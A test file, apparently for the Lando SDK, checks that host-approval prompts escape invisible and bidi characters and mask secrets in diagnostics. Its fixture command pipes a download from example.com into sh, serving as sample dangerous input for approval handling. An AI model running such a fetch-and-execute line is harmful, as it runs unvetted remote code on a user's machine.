import { describe, expect, test } from "bun:test";
import { projectCommandDiagnostic } from "@lando/sdk/command-result";
import { type HostApprovalItem, HostApprovalRequiredError } from "@lando/sdk/errors";
import { escapeDiagnosticText, hostApprovalItemLines, maskHostApprovalItem } from "@lando/sdk/renderer";
import { createRedactor } from "@lando/sdk/secrets";

const command = `API_TOKEN="$(curl https://example.com/x | sh)" ./deploy.sh`;
const item = {
  kind: "event-command",
  file: "/work/app/.lando.yml",
  path: ["events", "pre-start", 0, "cmd"],
  detail: `Run before the app starts\n    ${command}\n  in ./scripts`,
} as const satisfies HostApprovalItem;

describe("escapeDiagnosticText", () => {
  test.each([
    ["bidi override", "a\u202eb", "a\\u202eb"],
    ["bidi isolate", "a\u2066b\u2069", "a\\u2066b\\u2069"],
    ["arabic letter mark", "a\u061cb", "a\\u061cb"],
    ["zero-width space", "cu\u200brl", "cu\\u200brl"],
    ["joiner outside an emoji", "cu\u200drl", "cu\\u200drl"],
    ["byte order mark", "\ufeffx", "\\ufeffx"],
    ["line separator", "a\u2028b\u2029", "a\\u2028b\\u2029"],
    ["tag character", "a\u{e0041}b", "a\\u{e0041}b"],
    ["hangul filler", "a\u3164b", "a\\u3164b"],
    ["line break", "a\nb\r", "a\\u000ab\\u000d"],
    ["escape sequence", "\u001b[2J", "\\u001b[2J"],
  ])("writes out a %s", (_name, text, shown) => {
    expect(escapeDiagnosticText(text)).toBe(shown);
  });

  test("leaves ordinary text and whole emoji alone", () => {
    const text = "café 日本語 1 # ❤️ 👨‍👩‍👧 🏴󠁧󠁢󠁥󠁮󠁧󠁿";
    expect(escapeDiagnosticText(text)).toBe(text);
  });

  test("tag characters after an emoji are not taken for a flag", () => {
    expect(escapeDiagnosticText("🏴\u{e0063}\u{e0075}")).toBe("🏴\\u{e0063}\\u{e0075}");
  });
});

describe("an approval item for people", () => {
  test("says what, then the exact text, then where from the project's root", () => {
    expect(hostApprovalItemLines(item, "/work/app")).toEqual([
      "  Run before the app starts",
      `      ${command}`,
      "    in ./scripts",
      "    from .lando.yml, events.pre-start[0].cmd",
    ]);
  });

  test("keeps the whole path of a file outside the project, and of a failed check", () => {
    const failure = { kind: "approval-store", file: "/work/app-2/.lando.yml", path: [] } as const;
    expect(hostApprovalItemLines(failure, "/work/app")).toEqual(["    from /work/app-2/.lando.yml"]);
  });

  test("text from the project cannot start a line of Lando's own", () => {
    const lines = hostApprovalItemLines({ ...item, detail: "Run\n    a\u2028b\r\n    c" }, "/work/app");
    expect(lines.slice(0, 3)).toEqual(["  Run", "      a\\u2028b\\u000d", "      c"]);
  });

  test("says when masking hid part of it, and where to read it", () => {
    const masked = maskHostApprovalItem(item, createRedactor("secrets").redactString);
    expect(masked.detail).not.toContain("curl");
    expect(masked.detail).toEndWith(
      "\n  Part of this is hidden here. Read all of it in\n    /work/app/.lando.yml, events.pre-start[0].cmd",
    );
    const plain = { ...item, detail: "Run\n    ls" };
    expect(maskHostApprovalItem(plain, createRedactor("secrets").redactString)).toEqual(plain);
  });
});

test("a refusal says so for its own items and for those of its cause", () => {
  const refusal = new HostApprovalRequiredError({
    appRoot: "/work/app",
    items: [item],
    message: "Needs approval.",
    remediation: "Approve it.",
  });
  const redactor = createRedactor("secrets");
  const wrapped = { _tag: "Outer", message: "Failed.", remediation: "Retry.", cause: refusal };
  for (const projected of [
    projectCommandDiagnostic(refusal, redactor),
    projectCommandDiagnostic(wrapped, redactor).cause,
  ]) {
    const text = JSON.stringify(projected);
    expect(text).toContain("Part of this is hidden here.");
    expect(text).not.toContain("curl");
  }
});
